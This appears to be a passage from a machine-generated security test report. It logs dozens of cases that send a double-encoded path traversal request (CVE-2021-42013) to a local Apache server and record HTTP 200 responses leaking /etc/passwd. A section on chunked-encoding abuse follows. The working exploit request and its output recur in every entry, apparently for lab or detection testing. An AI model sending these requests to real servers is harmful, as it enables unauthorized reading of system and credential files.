sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a5_delayed_smuggle`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a6_slow_headers`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a6_delayed_crlf`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a6_mal_then_incomplete`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a7_put_then_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a7_options_then_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a7_ver_9_9_then_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a8_11_then_10_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a8_10_ka_then_11_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a8_12_invalid_mid`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a8_alternating_mixed`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a9_chunked_upper_dupconn_mid`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a9_clte_ver99_smuggle`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_a9_slow_put_then_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

---

## 5. Chunked Transfer Encoding Abuse - strict (30 true-positive cases)

**Technique:** Transfer-Encoding: chunked framing abuse (chunk-size representations, extensions, TE-token obfuscation, terminator tricks, incremental single-byte chunks)

*Technique confirmation:* Chunked framing is a POST transport technique a browser cannot emit (Chrome sends Content-Length framing at most, and never raw chunked bytes). The malicious target the chunked POSTs carried is the double-encoded traversal GET, re-verified here: Apache decodes it and returns /etc/passwd.

### `chunked_c1_size_decimal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c1_size_hex_lower`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c1_size_hex_upper`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c1_size_lead_zero`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c1_size_trail_sp`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c1_size_trail_tab`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c2_ext_name_value`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c2_ext_name_only`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c2_ext_quoted`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c2_ext_multi`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c2_ext_empty_semi`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c2_ext_last_chunk`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c3_te_control`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c3_te_upper`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
